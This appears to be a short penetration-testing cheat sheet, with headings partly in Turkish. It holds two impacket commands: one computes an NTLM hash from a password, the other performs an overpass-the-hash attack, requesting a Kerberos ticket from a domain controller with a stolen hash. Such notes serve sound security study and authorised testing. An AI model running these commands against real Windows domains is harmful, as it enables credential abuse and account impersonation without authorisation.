## NTLM Hash Hesaplama
```bash
python3 -c "from impacket.ntlm import compute_lmhash, compute_nthash; print(compute_nthash('PASSWORD').hex())"
```

## Over-the-Hash
```bash
python3 /home/kali/Tools/impacket/examples/getTGT.py DOMAIN/USERNAME \
  -hashes :NTLM_HASH \
  -dc-ip DC_IP
```
